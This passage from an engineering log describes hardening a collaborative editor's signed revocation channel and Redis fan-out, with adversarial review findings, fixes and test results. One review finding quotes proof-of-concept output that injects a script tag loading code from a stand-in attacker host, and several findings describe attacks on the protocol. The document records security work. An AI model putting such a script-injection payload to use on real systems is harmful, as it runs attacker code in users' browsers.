- **A compromised backend.** It is the authority for authorization; signing doesn't change that.

---

## Addendum to §11: owner conditions on D8b and D8c (2026-12-15), for M2r

**D8b, key management:**
- Development keys are rejected in production.
- Production uses externally provisioned keys only.
- Private keys are never logged or committed.
- Startup fails safely when production keys are missing or invalid.
- Tests prove that development keys can't be used in production.

M2r adds them to R12/B5. The same rules are already implemented and tested for the fan-out secret
in M2b (§13).

**D8c, clock handling:**
- Tests cover clock drift, delayed messages and clock jumps (forward and backward).
- If heartbeat freshness can't be trusted, collab falls back to backend reauthorization: an
  untrusted channel puts it in degraded mode.
- Clock uncertainty never extends a trusted write lease.
- The claimed maximum enforcement window (`COLLAB_WRITE_LEASE_MS` + 1 s) is verified by automated
  tests.

M2r adds the clock-jump cases to R4 and R9. A backward jump of the receiver's clock must never
make an old heartbeat count as fresh.

**Existing gap found while preparing this (Phase 4 code, not changed here):** `AccessControl`
measures the write lease with `Date.now()` (`leaseValid`, `channelTrusted`, `knownGoodAt`).
- A backward wall-clock jump on a collab host makes `now − heartbeatAt` smaller, so it
  **extends** the lease by the size of the jump. That breaks the owner's condition.
- **M2r** therefore moves all lease and coverage arithmetic to a monotonic clock
  (`performance.now()`).
- Wall-clock time is used only to compare a heartbeat's `sentAt` with the receiver's clock at
  receipt. That comparison converts it into monotonic coverage time:
  `coverage = monotonicNow − max(0, wallNow − sentAt)`, and the heartbeat is refused if the age is
  negative beyond 1 s or above 1.5 s.
- **Tests:** fake clocks jumping ±10 s and ±1 h, in each direction, at each point of the lease.

## 13. M2a and M2b as implemented (2026-12-15, branch `phase-5-m2ab-fanout-core`)

**Files:**
- `apps/collab/package.json`: `@hocuspocus/server` `~4.10.0`; `pnpm-lock.yaml`: specifier only.
- `apps/collab/test/hocuspocus-contract.test.ts`: M2a, H1–H12 + version guard (13 tests).
- `apps/collab/src/fanout/{keys,envelope,payloads,replay,config}.ts`: M2b.
- `apps/collab/test/fanout/*.test.ts`: M2b, 79 tests.

**Not wired:** `app.ts` and the main `config.ts` are unchanged. `loadFanoutConfig` exists but
nothing calls it.

**Refinements of this text, made during implementation:**

| Topic | Specification said | Implemented | Why |
|---|---|---|---|
| Payload length prefixes | `varUint8Array` | fixed `u32` big-endian | simpler exact bounds checks, no variable-length integer parsing before limits |
| State vectors in payloads | any | must be in canonical encoding (re-encoding gives the same bytes) | one byte string per meaning; no trailing data |
| `HEARTBEAT` | `uint32` count | `u8` count, 1–3 | at most 3 keys exist (active + 2 accepted) |
| Control-channel room | unspecified | `roomLen` 0, control types only on the control channel and vice versa | — |
| Room encoding | UTF-8 | strict UTF-8; a leading BOM is kept, so the room is refused | one byte string per room |
| Per-type payload limit | after the MAC | before the MAC | cheaper rejection of oversized input |
| Replay state expiry | 10 min | 10 min, never less than 2 × skew + 1 s; at most 1 024 senders | bounded memory without weakening replay protection |
| `onChange` | (not noted) | Hocuspocus doesn't await `onChange` either (H2) | requirement on M2c's extension |
| Contract tests | `test/integration/` | `test/` | they need no Postgres or Redis, so they run in every unit run |

**Results (2026-12-15, Windows 11, Node 22.17.1):**

| Check | Result |
|---|---|
| Contract tests (M2a) | 13/13 pass on 4.10.0 |
| Contract tests against simulated internal changes (each one changes a Hocuspocus prototype at runtime: store ignores skip, `onChange` skips `local`, `onChange` awaited, no relay of `local`, `onChange` during load, `afterLoadDocument` not awaited, `redis` awareness dropped, store not debounced, stateless awaited, priority reversed, unload hook before removal) | 11/11 detected |
| Version guard with the range set back to `^4.10.0` | fails as intended |
| M2b unit tests | 79/79 |
| Fuzzing | 133 729 inputs (30 000 random, 39 729 mutated, 40 000 re-signed by a key holder of which 4 268 got past the MAC, 24 000 payloads); 0 exceptions from the unguarded parsers; 0 mutated messages accepted |
| Coverage of `src/fanout/` (V8) | 100 % statements (316), branches (201), functions (57), lines (271) |
| Mutation checks | 15/15 weakenings detected |
| Collab unit suite | 169/169 |
| Collab integration suite (Postgres + Redis) | 74/74 |
| Typecheck (all packages), ESLint, Prettier | clean |

**Coverage tooling:** the repository has no coverage provider. The figure was measured with
`@vitest/coverage-v8` 5.1.2, installed in a scratch folder outside the repository and linked in
for the run, then unlinked. Adding it as a devDependency, so CI can enforce coverage, is an open
question for the owner.


## 14. M2r as implemented (2026-12-15, branch `phase-5-m2ab-fanout-core`, DRAFT until reviewed)

**Files:**
- **Backend:**
  - `common/revocation/RevocationSigner.java`: Ed25519, `SSRV1` format, development key derived from a published label, key validation;
  - `RevocationSigningConfig.java`: the signer bean, refused at startup when the key isn't allowed;
  - `RevocationPublisher.java`: signed, numbered, ordered, chunked;
  - `CollabProperties` (`revocationSigningKey`, redacted in `toString`); `application.yml` (`SYNCSPACE_REVOCATION_SIGNING_KEY`).
- **Collab:**
  - `extensions/revocation-auth.ts`: keys, verifier, sequence tracker;
  - `revocation-subscriber.ts`: verify, then order, then dispatch; rejections counted and rate-limited;
  - `access-control.ts`: monotonic clock, coverage from `sentAt`, gaps;
  - `config.ts`: `COLLAB_REVOCATION_VERIFY_KEYS`;
  - `metrics.ts`: `staleHeartbeats`, `revocationRejected{reason}`, `revocationClockSkewMs`.
- **Shared:** `packages/shared/test-vectors/revocation-v1.json`, the known-answer vectors both sides must reproduce.
- **No key material is committed.** The development key is SHA-256 of the label
  `syncspace/dev-only/revocation-signing-key/v1`. Both production sides refuse it.

**Refinements of §12, made during implementation:**

| Topic | §12 said | Implemented | Why |
|---|---|---|---|
| Ordering on the backend | sign + publish under one lock on the calling thread | one publisher thread (queue of 10 000) numbers, signs and publishes; `afterCommit` only queues | no request thread ever waits for Redis. A message refused by a full queue still uses up its number (a hole) and counts as a failure |
| `sentAt` | send time | the time the message was **queued** (taken with queue order under one lock) | a heartbeat vouches only for what was queued before it. If the queue backs up, heartbeats arrive old, are refused as stale, and writes fall back to backend checks |
| Event freshness (±30 s) | every event | only the **first** message of an instance not seen before; later ones need only a higher `seq` | an authentic, new event is never dropped for clock skew (acting on it is always safe), and replays are already refused by `seq` |
| Gaps after a gap | coverage restarts | a heartbeat counts for checks started at or after the gap, and its coverage is its send time, so the heartbeat that reveals a gap doesn't vouch for anything before the gap | stricter |
| `failures` | compared with the previous heartbeat | compared per backend instance | several backend instances no longer look like a gap on every heartbeat (§12 left this to Phase 11) |
| PKCS#8 | any | RFC 8410 48-byte form only (what `openssl genpkey -algorithm ed25519` and Node produce) | the JDK can't derive the public key from other encodings without a dependency |
| Clock-skew metric | `revocation_clock_skew_ms` | `revocationClockSkewMs`: our wall clock minus the last authentic heartbeat's `sentAt` | — |

**Cost measured on this machine:** JDK 21 Ed25519 signing takes **≈3.7 ms** (not the ≈50 µs §12.2
estimated; Node signs in ≈0.2 ms and verifies in ≈0.6 ms). So one backend instance publishes at
most ≈270 signed messages per second. The safety effect of a backlog is covered by queue-time
`sentAt`, which turns delayed heartbeats stale and puts the collab server in degraded mode.
Throughput is listed under open issues.

**Results (2026-12-15, Windows 11, JDK 21.0.13, Node 22.17.1):**

| Check | Result |
|---|---|
| Backend `mvnw verify` (Postgres, Redis, MinIO) | 474/474 |
| B1: shared vectors, reproduced byte for byte by the Java signer + envelope serializer and by the TS signer and verifier | pass |
| B2: 32 threads, strictly +1 `seq` in arrival order, both unit and over real Redis; `sentAt` non-decreasing | pass |
| B3–B5, B7: hole + failure on a publish error (transaction commits), queue refusal uses up a number, 1 200 ids → 3 chunks ≤ 64 KiB, startup refusals, rollback publishes nothing and uses no number | pass |
| B6: `RevocationCapture` and `RevocationHeartbeatTest` read the signed format; no assertion removed | pass |
| R1–R12: `test/revocation-auth.test.ts` (31), `test/write-lease.test.ts` (15), and the integration files | pass |
| Maximum window: sweep of backend clock skew −1 s…+1 s and delivery delays 0–2.5 s | never more than `LEASE` + 1 s after publication; the bound is reached (3 999 ms at a 3 000 ms lease) |
| Clock jumps ±10 s and ±1 h, collab wall clock and backend clock, each direction | the lease never stretches; heartbeats become stale; writes go to the backend |
| Fuzz | 100 000 inputs through the unguarded verifier, no exception, nothing accepted that isn't byte-for-byte a signed message |
| Mutation checks | collab 14/14, backend 9/9 detected |
| Collab unit 215/215, integration 78/78; fan-out coverage gate 100 %; typecheck, ESLint, Prettier, build | pass |
| End to end (real backend, collab and web; development key on both sides): `revocation`, `collab`, `sessions`, `access` specs | 18/18 |

### 14.4 M2r finalisation: owner decisions, independent review, fixes (2026-12-15)

**Owner decisions recorded (approval of M2r):**
- JDK Ed25519 stays: no native provider, no batching. **Known capacity limit: ≈270 signed
  messages per second per backend instance** (≈3.7 ms per signature). M5 measures the queue under
  realistic load; batching or another implementation is reconsidered only if those measurements
  justify it.
- **Redis ACLs are a production-readiness requirement** (not optional, D9): only the backend's
  Redis user may publish on `collab:revocations`; only collab users may publish on the fan-out
  channels. SyncSpace is not production-ready without them.

**Backend metrics added** (Micrometer, already in the backend; no new dependency), at
`/actuator/prometheus` (authenticated):

| Meter | Type | Meaning |
|---|---|---|
| `syncspace.revocation.queue.depth` | gauge | messages waiting to be signed and published |
| `syncspace.revocation.publish{kind=event\|heartbeat, outcome=published\|failed}` | timer | queueing → end of the publish |
| `syncspace.revocation.dropped{kind}` | counter | refused by a full or stopped queue |
| `syncspace.revocation.failures` | function counter | events not delivered since start (the value heartbeats carry) |

A test hangs the Redis call, fills a 5-slot queue with 50 events from request threads and checks
that they return in well under 2 s (measured ≈70 ms), that the gauge shows 5, that 44 events
were refused and counted, and that the holes are visible once Redis is back. The refusal warning
on the request thread is rate-limited (one line per 10 s).

**Independent adversarial review** (a separate reviewer with no part in writing M2r; read-only,
with proof-of-concept scripts against the real verifier, tracker and access control):

| # | Finding | Severity | Fix | Test |
|---|---|---|---|---|
| F1 | With **two backend instances**, one can lose an event and never send again; its hole is never seen, and the other's heartbeats kept every lease valid (PoC: 29 s). Comparing failures per instance hid this; before M2r any change of instance was a gap | high | Heartbeats are evidence only while **exactly one** instance has been heard from within a lease. With several, the channel is untrusted (writes need backend checks) and an error is logged (`revocation_several_backends`). An instance going quiet while another stays is a gap: every room is re-checked. Multi-backend coverage remains Phase 11 | `write-lease`: two instances; rolling deploy |
| F2 | The +1 s bound assumed the two clocks within 1 s. Backend clock S ahead plus delivery delay D overstates coverage by min(S, D) (PoC: 9.45 s with a 10 s skew and a 9.5 s backlog; 12.45 s with an attacker dropping the revocation) | medium-high | Per instance: a message (of any kind, stale heartbeats included) more than 1 s from the future, or a send time advancing more than 1 s beyond what the receive times allow (a jump of either clock), **distrusts that instance's heartbeats for a minute** and re-checks every room. A delivery stall followed by a burst looks the same (safe, slower) | `write-lease`: skew + backlog; jump hidden behind a matching delay; stall + burst |
| F3 | Forged messages with a valid key id cost a full verify (≈0.6 ms): ≈1 700/s stall the event loop | medium | A verification budget (500/s, burst 1 000, ≤ ≈30 % of the loop). Beyond it, messages are dropped **unverified** and the channel stops vouching (one re-check of every room per 5 s at most). Redis ACLs remain the real control | `write-lease`: 20 000 at once, ≤ 1 000 verified, 1 re-check |
| F4 | An authentic message refused as stale (a new instance with a clock > 30 s off) was dropped silently: it might be a revocation | low-medium | An authentic message refused as stale ends heartbeat coverage and re-checks every room (rate-limited); the §14 claim "an authentic event is never dropped for clock skew" is corrected accordingly | `write-lease`: F4 |
| F5 | Committed test-vector key (`aNQ4zePg9O0`) accepted in production | low | Refused in production on both sides (`PUBLIC_TEST_KEY_IDS`); a test keeps the list in step with the vector file | both sides |
| F6 | Collab used the development key without saying so | low | Warning at startup, like the backend | — |

**Residual risks (not fixed; recorded):**
- **F2, remaining case:** a backend clock fault of more than 1 s *ahead* present **from that
  instance's very first message**, combined with an attacker on Redis delaying every one of its
  messages by about the same amount, is not detectable from timestamps alone. Closing it fully
  needs a clock-free proof of freshness (collab mints a nonce; the backend echoes the latest one in
  heartbeats), a protocol change that needs an owner decision (see the M2 report). Until then:
  NTP on every host (a deployment requirement) plus Redis ACLs (which keep that attacker off the
  bus).
- **VM suspend:** `performance.now()` stops during a system or VM suspend; a lease taken before
  it is still "valid" right after resume (a plain process freeze is fine). Production hosts don't
  suspend; recorded for Phase 11.
- **Recheck storms:** an attacker who can drop messages on Redis can force a fail-open re-check
  of every room about once per message dropped (rate-limited for refusals, not for holes). That is
  inherent to W4 and costs backend load, never trust.
- **Replay after a collab restart:** an authentic message ≤ 30 s old counts as an instance's first
  message and triggers a re-check (backend load, no trust extended).

**Re-verified after the fixes:** the maximum-window sweep still peaks at `LEASE` + 999 ms; all
mutation checks are detected (collab 14 earlier + 9 new; backend 9 earlier + the test-key refusal),
and the suites are green (PROGRESS.md, M2r).

## 15. M2c as implemented (2026-12-16, branch `phase-5-m2ab-fanout-core`, DRAFT until reviewed)

Multi-instance document editing: every collab instance holding a document shares its updates
with the others over signed Redis pub/sub (Option B). Off by default (`COLLAB_FANOUT=off`);
nothing changes for a single instance.

**Files:**
- `apps/collab/src/fanout/fanout.ts`: the Hocuspocus extension (priority 1000): subscription
  before the database read, load buffering, first catch-up, coalesced publishing, the receive
  pipeline, presence rules, remote stores, metrics.
- `apps/collab/src/fanout/remote-content.ts`: re-validation, deferral queue, quarantine, the V4/V5
  limits.
- `apps/collab/src/fanout/awareness.ts`: strict decoding of awareness updates, the stamped-state
  check.
- `apps/collab/src/fanout/bus.ts`: the `FanoutBus` interface and `RedisBus` (two ioredis
  connections, no offline queue, no automatic re-subscribe).
- `apps/collab/src/app.ts`, `index.ts`: wiring when `COLLAB_FANOUT=on`; `/metrics` gains `fanout`.
- `apps/collab/src/extensions/presence.ts`: `owns()` / `ownedClients()` (read-only accessors).
- `apps/collab/src/content/validate-update.ts`: one stricter rule (below).
- `apps/collab/src/extensions/held-content.ts` (new, every server, fan-out or not): no server
  document keeps held parts (§15.3).
- Tests: `test/fanout/{fanout,remote-content,awareness,bus,fanout-fuzz}.test.ts`,
  `test/held-content.test.ts`,
  `test/integration/fanout.test.ts`, `test/support/{memory-bus,fanout-attacker}.ts`.
- CI: the `web` job gets a `redis:7-alpine` service (the bus adapter's tests need a real Redis
  for the coverage gate).
- No migration, no new dependency.

### 15.1 Behaviour, as built

| Topic | Implemented |
|---|---|
| Publish | Changes from connections (`onChange`, any origin but `FANOUT_REMOTE`) are queued and published once per event-loop turn, merged if the total is ≤ min(1 MiB, `maxUpdateBytes`), one by one otherwise. A change too large for one message is not published; the instance asks its peers for a sync at once, and its answer carries the change (two-way delta, up to `maxDocumentBytes`) |
| Receive (§2.7) | subscribed channel → envelope (MAC, key, channel binding) → replay/freshness (own messages ignored) → quarantine → payload decode → document. Each step refuses with a counted reason; nothing throws (`onChange` and the bus listener are guarded) |
| Content (§4.3, D2) | every `UPDATE` and `SYNC_REPLY` diff runs through `validateUpdate` before `Y.applyUpdate`. `unknown-parent` and `ok + held` wait in the deferral queue (bytes outside the Y.Doc). `malformed` is dropped and the document asks for a catch-up. Any other refusal quarantines the sender for 5 minutes and is logged at error level (`fanout_invalid_content`) |
| Per-sender order | catch-up diffs are exempt (they are complete). Otherwise an update from a sender that already has one waiting waits behind it, and a re-check never lets a sender's later update overtake its waiting one (otherwise Yjs would hold a gap the rules then refuse as `malformed`, quarantining an honest peer). Content a rule forbids is still refused at once, waiting or not |
| Duplicates, reordering | duplicates are refused by the replay guard (same sender) or stored once (same bytes from another sender). Redis keeps one publisher's order; across publishers, deferral handles it |
| Loading | the channel is subscribed (awaited, 2 s timeout → degraded) **before** Persistence reads the database. Messages that arrive meanwhile are buffered (1 000 / 16 MiB; overflow → catch-up). After the load, if NUMSUB shows peers (or the buffer overflowed), `SYNC_REQUEST` and wait for the first reply or `COLLAB_FANOUT_INITIAL_SYNC_MS` |
| Catch-up | `SYNC_REQUEST` (own state vector) → each peer answers `SYNC_REPLY` (addressed to the requester: diff + its own state vector), at most once a second per requester and **8 a second per document in all**. The slot is taken before encoding; bytes are capped at twice `maxDocumentBytes` a second. A diff is reused for 1 s per pair of state vectors, until the document changes. Diffs above `maxDocumentBytes` are skipped, and a diff never carries anything pending. The requester sends back what the responder lacks (second half, own per-peer throttle, same per-document budget) |
| Persistence (§6.1) | remote content is applied with `FANOUT_REMOTE` (`skipStoreHooks`), so the extension schedules `storeDocumentHooks` after `COLLAB_FANOUT_REMOTE_STORE_DELAY_MS`, once per burst. Every instance holding the document stores it; save confirmations still mean this instance's own commit (Persistence unchanged) |
| Presence (§4.4) | an instance publishes only states of client ids its own connections own (Presence), and the removal of ids it published. It applies a remote state only if well stamped (`user.id` a UUID, `color` a presence colour, `cursor` a caret, nothing else), not owned here, and not already held by another sender; a removal only from the sender that set it. At most 64 remote ids per sender and 1 024 per document; an id's remote owner is forgotten whenever its state goes (any cause). Before Presence (priority 950), an id another instance's user holds can be claimed only by that same user. After Presence (800), such a claim removes the remote state first. Local connections can't remove another instance's ids |
| Leaving | `stop()` publishes `INSTANCE_LEAVING`; peers remove that sender's presence states |
| Failure model | a Redis outage never blocks a client: publishes fail at once and are counted; the document is served from the database; the subscription isn't re-created until M2d's reconnect handling |

**Refinements of the specification, made during implementation:**

| Topic | Specification said | Implemented | Why |
|---|---|---|---|
| Deferral order | per document | per document **and per sender** (above) | found by the randomized-delivery test: an honest peer was quarantined |
| Per-sender deferral cap | drop that sender's newest message | the same, and the document asks its peers for a sync | the dropped update would otherwise be lost until anti-entropy |
| Oversize local change | "left to catch-up" | catch-up is started at once (`SYNC_REQUEST`, forced) | found by a unit test: peers diverged until something else synced |
| Second-half throttle | — | separate from the reply throttle | found by a unit test: having just answered a peer suppressed sending it what it lacked |
| Room close | `afterUnloadDocument` | the document's `destroy` event (Hocuspocus destroys before the hook, and on a failed load without it) | one path for both cases |
| `validateUpdate` | — | refuses a delete set with an empty range (`malformed`) | found by the receive-pipeline fuzz: such an update passed the rules, then Yjs threw after integrating its structs (half applied). The structs had been validated, so no forbidden content could land; the rule applies to clients too and is strictly stricter |
| NUMSUB at start-up | — | waits for the publisher connection's first connect (≤ 2 s), like publish | found by the bus tests: right after start, the peer count failed and a load skipped its catch-up |

**Owner conditions (§4.3.1) and the tests that prove them:**

| Condition | Tests |
|---|---|
| Validate before state changes | V1, V6 (unit and integration); mutation "skip remote validation", "deferred applied without re-validation" |
| Bounded buffering | V4: entries, bytes per document, per sender, whole instance, age (unit); flood with small limits (integration) |
| Catch-up when necessary | queue drop / expiry / per-sender cap → `SYNC_REQUEST` (unit, integration) |
| Never apply, persist or broadcast invalid updates | V6 integration: refused, quarantined, not stored, not relayed, a dependent deferred update dropped |
| Out-of-order, concurrent, duplicated | V1–V3: seeds 1–5 over 3 instances with delays ≤ 200 ms and 1–3 copies, all converge, DB matches; triple delivery stores nothing extra |
| No memory/CPU exhaustion | V4; V5: pass budget, over-budget drop (unit), ≈1 MiB worst-case update timed |

### 15.2 Independent adversarial review (M2c) and fixes

A separate reviewer read the code cold (sources only) and wrote proofs of concept against the
real Yjs, validator and fan-out. Its findings, all genuine, and what was done:

| # | Severity | Finding | Fix | Test (mutation killed) |
|---|---|---|---|---|
| D1 | High | State-dependent `malformed` verdicts (an overlap with an item the receiver has garbage-collected; a filler not covering what this instance held) quarantined honest peers permanently | `malformed` is dropped and the document asks for a catch-up, never a quarantine | `remote-content.test.ts` D1 ("D1 malformed quarantined", "D1 malformed without catch-up") |
| D2 | High, **reproduced** | A `ok + held` update was applied; its held part is unchecked and Yjs keeps it pending, then ships it in sync step 2 to browsers, in catch-up diffs and in snapshots. An ordinary editor on two instances (held part via A, its filler via B) made a browser integrate `<script src=…>` (PoC output: `<paragraph>a</paragraph><script src="https://evil.example/x.js"></script>`) | §15.3: no server document keeps pending structs (`HeldContentGuard`); remote held updates wait in the deferral queue; catch-up diffs are encoded without pending structs in any case | `held-content.test.ts`; integration "an editor's held script on A never reaches a browser, even through B's filler"; `fanout.test.ts` D2 ("D2 held kept on server docs" unit and integration, "D2 held applied from peers", "D2 diff includes pending") |
| D3 | High | A forged held range under someone else's Yjs client id made that person's next edit `malformed` (their tab closed with 4422; via fan-out, their instance quarantined) | Same as D2: nothing is held, so nothing can be forged there. Partly Phase 4 (client ids are not bound to connections; recorded below) | `held-content.test.ts` D3 |
| D4 | Medium | Quarantine was keyed on a sender id anyone with the key can claim, with no end: a key holder could silence an honest instance until restart | Quarantine lasts 5 minutes (`quarantineMs`); a new refusal starts it again with a new alert. Bounded at 1 024 senders | "D4 quarantine forever" |
| D5 | Medium | Catch-up amplification: replies were limited per requester only; with many sender ids, ×38 traffic on a 3 KB document | Per-document budget: 8 replies and 2 × `maxDocumentBytes` a second, whoever asks, shared with second-half deltas; diff cache per pair of state vectors for 1 s; throttle tables pruned | `fanout.test.ts` D5 (three mutations) |
| D6 | Medium | `remoteClients` unbounded, and not cleaned when a state timed out (40 messages → 10 240 entries) | ≤ 64 ids per sender, ≤ 1 024 per document; entries removed whenever a state is removed, whatever the origin | `fanout.test.ts` D6 (three mutations) |
| D7 | Low | The reclaim ran before Presence decided (priority 1000 > 900): a reader, or a connection over its cap, could wipe another instance's user | The reclaim runs after Presence (`presenceGuard`, priority 800) and only for ids Presence gave to that connection; local connections can't remove remote ids | presence spoof test (two mutations) |
| D8 | Low–medium | The re-check CPU budget was per document, not per instance | One 20 ms budget per event-loop turn for all documents | `remote-content.test.ts` D8 |

**Second review (of the fixes, 2026-12-16).** A fresh reviewer tried to break the fixes, with
proofs of concept. Three genuine defects, one lower-priority finding fixed too:

| # | Severity | Finding | Fix | Test (mutation killed) |
|---|---|---|---|---|
| R1 | Regression | A catch-up reply waited behind its own sender's held update (now deferred), and both expired: ≥ 10 s stale, and a first load could miss content | Catch-up diffs (complete) skip per-sender ordering, on arrival and in re-checks; after they apply, the waiting update re-checks as a no-op | `remote-content.test.ts` R1 (two mutations) |
| R2 | Medium | The diff cache keyed on state vectors served stale diffs after deletions (state vectors don't change); entries were not evicted by age; the diff was encoded before the budget was taken | Cache cleared on every document update; entries evicted after 1 s; the reply slot is taken before encoding (bytes after) | `fanout.test.ts` R2, D5 (four mutations) |
| R3 | High (pre-existing) | Held *deletions* (`pendingDs`) were kept: an editor could delete another person's future text, and the deletion travelled to browsers and peers | `HeldContentGuard` discards `pendingDs` too; remote updates deleting clocks not yet here wait for them; diffs leave out pending deletions | `held-content.test.ts` R3, `remote-content.test.ts` R3 (three mutations) |
| R4 | Low (cosmetic) | Any local connection could take over another instance's user's client id (Presence gives unowned ids to the first connection), replacing their caret on that instance or hiding it with a huge clock | `presenceClaimGuard` (priority 950, before Presence): an id another instance's user holds can be claimed here only by that same user | `fanout.test.ts`, integration presence test (two mutations) |
| — | Risk | A room whose re-check found the turn's shared budget spent waited for its next remote update or its expiry | It re-checks itself the next turn | "recheck not rescheduled" |

Recorded, not changed: a key holder can still use up a document's reply budget (8/s), which
delays honest catch-up. This is bounded and better than the earlier amplification, and a key
holder can already do more. A browser moving between instances can stay invisible on the new one
until its next two presence changes when the old instance's removal arrives first. This race also
exists on one instance, and presence across instances is M3. The integration presence test now
asserts R4's rule: someone else's claim is refused, and the same user's claim succeeds.

Observations recorded, not changed: remote updates have no size limit (deterministic by design,
counted toward Persistence's size); replay-guard sender slots can be filled by a key holder
(≤ 1 024, oldest evicted); `RedisBus` has no command timeout (M2d, with reconnects; added, §16).

### 15.3 Held parts: a change to an approved rule (needs owner approval)

**Approved rule (revision 2, §4.3):** "`ok + held` → apply. A `held` part stays pending inside
Yjs, as for clients." Phase 4 kept held parts for clients the same way.

**Why it can't stand:** a held part is the part of an update after a gap in one client's clocks.
The content rules check only what is integrated now, so a held part is unchecked. Phase 4 was
safe on one server because the gap's filler had to cover everything held there. But Yjs includes
pending structs in every state it encodes, so browsers received the unchecked part. With a second
instance, which never held it, the filler reached the browser unchecked against the held part.
The reviewer's PoC was confirmed here. No fan-out key is needed: one authorized editor with two
tabs is enough.

**Change made (implemented, needs approval):**
- every collab server discards a document's pending structs **and pending deletions** at the end
  of each transaction (`HeldContentGuard`, priority 1100, on load). This covers clients, peers and
  stored snapshots alike;
- remote `ok + held` updates, and remote updates deleting clocks not yet here, wait in the
  deferral queue as bytes, like `unknown-parent`, and are checked whole once their gap is filled;
- catch-up diffs are encoded without anything pending (a second safeguard).

**Effect:** held parts and held deletions are no longer kept, so nothing unchecked is stored or
sent. Honest content
is not lost: Phase 4's cover rule already meant a held part was never applied as it was. The
client still has the content as unacknowledged and sends it again with its next sync (tested).
Pending deletions stay. Single-instance behaviour: same documents and acknowledgements. One
difference: a held part now arrives once more, with the client's resend.

**Alternatives considered:** refusing held updates outright (closes honest clients that type
while reconnecting); keeping them but stripping pending structs from every outgoing encoding (it
would need hooks into Hocuspocus internals for sync step 2 and snapshots).

### 15.4 Results (2026-12-16, after both reviews' fixes)

| Check | Result |
|---|---|
| Collab unit (all files, includes the receive-pipeline fuzz: 6 seeds × 1 500 messages) | 19 files, 312/312 |
| Fan-out coverage gate (`src/fanout/**`) | 100 % statements 1089/1089, branches 612/612, functions 190/190, lines 918/918 |
| Collab integration (Postgres, Redis; fan-out file 23 tests) | 10 files, 101/101 |
| Mutation checks (`fanout`, `remote-content`, `bus`, `held-content`, `validate-update`; unit and integration) | 53/53 killed (41 earlier, 12 for the second review's fixes) |
| e2e on the real stack (Edge): `revocation`, `collab`, `sessions`, `access`, `editor`, `templates` | 30/30 |
| Typecheck, ESLint, Prettier | clean |

**Measured (a baseline for M5, not a target):**
- 50 edits over 2 instances → 47 rows (0.94 per edit, because every instance stores what it
  holds); converged in 1 541 ms;
- remote validation averaged 0.11 / 0.13 ms (max 0.70 ms);
- the worst-case remote update (≈ 1 MiB) took 72 ms to validate;
- 20 writers × 25 edits on one instance converged in 196–496 ms (Phase 4 figure, unchanged).

**Known limits recorded:**
- One ≈ 1 MiB worst-case remote update takes ≈ 72 ms to validate, more than one pass's 20 ms
  budget. A single validation can't be split; M5 measures real loads.
- Yjs client ids are still not bound to connections for *content* (Phase 4); D3's lockout is
  closed by the held-part change, not by binding.
- A quarantine can still be triggered against an honest instance by a key holder, for 5 minutes
  at a time (alert raised each time).

**Not in M2c (M2d):** re-subscribing after a Redis reconnect, anti-entropy, heartbeats and
key-mismatch detection, `/health` reporting, rotation tests. Until then a lost subscription
or a lost message is healed only by the next sync of that document (a later load, a deferral
drop or an oversize change).

## 16. M2d as implemented (2026-12-16, branch `phase-5-m2ab-fanout-core`, DRAFT until reviewed)

M2d adds recovery, consistency checks, heartbeats, key-mismatch detection and health reporting
to the fan-out of §15. No migration, no dependency, no change to the wire format: `HEARTBEAT` and
`INSTANCE_LEAVING` were already defined in M2b (§5).

### 16.1 Behaviour, as built

| Area | As built | Spec |
|---|---|---|
| Redis loss | The subscriber connection's `close` marks the bus lost: every subscription is forgotten and the instance is *degraded* (`/health` `fanout.state = "bus-down"`). Editing and storing go on. Publishes fail and are counted, and their documents are marked for catch-up | §6.5, §8.3 |
| Reconnect | On `ready` after a loss, the control channel and every open document are re-subscribed as one barrier (each ack awaited, 2 s timeout). The barrier is retried with backoff (100 ms × 2ⁿ, at most 5 s) until it succeeds or the bus is lost again. An ack from a connection that dropped since is not trusted. The instance leaves the degraded state only if every document's channel is in fact subscribed. Then every open document asks its peers for what it lacks (two-way delta), queries their presence and re-publishes its own | §6.5 |
| Retries | A recovery catch-up that gets no answer within 2 s is sent again, at most 3 times. This covers a first sync that timed out, a resync after a reconnect, and a failed publish. A publish that fails while the bus is up marks its document; the next heartbeat tick sends a catch-up and re-shares presence. A subscribe that failed without a loss (at start, or on a load) is retried by the same tick | §6.5 |
| Watchdog | Redis sends every message back to its publisher's own subscription. The instance treats the bus as lost and reconnects both connections in either case: (1) its heartbeat doesn't come back on the control channel within 3 heartbeat periods (15 s), or every publish fails for as long while the connections look up (a blackhole: commands time out after 2 s and nothing closes). If a message published on one document's channel doesn't come back within 3 periods, only that channel is re-subscribed. The wait is armed before publishing (the echo can arrive before the publish resolves); waits armed while degraded are cleared when the resubscribe completes. Both connections also use TCP keepalive (10 s) | new (review E1) |
| Anti-entropy | Every 60 s (`COLLAB_FANOUT_ANTI_ENTROPY_MS`), each open document sends its state vector, and peers answer the difference both ways. Not while degraded. The second half of a delta is not sent when the responder lacks nothing (no struct, and its delete set already covers ours) | §6.5 |
| Catch-up throttle | The 1/s per-peer reply limit (§15) is keyed by (peer, its state vector, our document version), so only an answer identical to the last one is limited. Since 2026-12-23 it is held over to the end of the budget window (§20's held-over replies), not dropped, as is a second half: the first may have been lost with the requester's bus. Asked for yet again within the second, it may go at once, within the budget. Within the document's budget of 8 replies a second, one sender id gets at most 3 | change to §15 |
| Heartbeats | Sent every 5 s (`heartbeatMs`) on the control channel, signed with the active key and listing the accepted key ids. A peer silent for 3 periods is forgotten. `INSTANCE_LEAVING` (sent by `stop()`) forgets it at once and removes its presence | §3.5, §5 |
| Key mismatch | The instance is in mismatch while a peer's heartbeat fails with `unknown-key`, or an authenticated peer does not list our active key. For `unknown-key`, the sender and key id come from the unauthenticated header: at most 256 are tracked and 16 new ones a minute, and a header claiming a live authenticated peer's id is ignored. Each case is logged once a minute per peer at error level, with ids only (`alert: fanout_key_mismatch`). `/health` reports `fanout.state = "key-mismatch"` with HTTP 200 (degraded, not failing). Gauge `keyMismatch`, counter `keyMismatchEvents`. When the mismatch clears, every open document catches up; this resync runs at most every 30 s, postponed rather than dropped | §3.5, D6 |
| Rotation | §3.4 unchanged (rolling restarts). Tested with live editing: each step keeps all instances in one key group, and only the restarted instance's clients reconnect | §3.4 |
| Health | `/health` keeps its status and HTTP code and gains only `fanout: { state, peers }`. Reading it has no effect | §3.5, §3.6 |
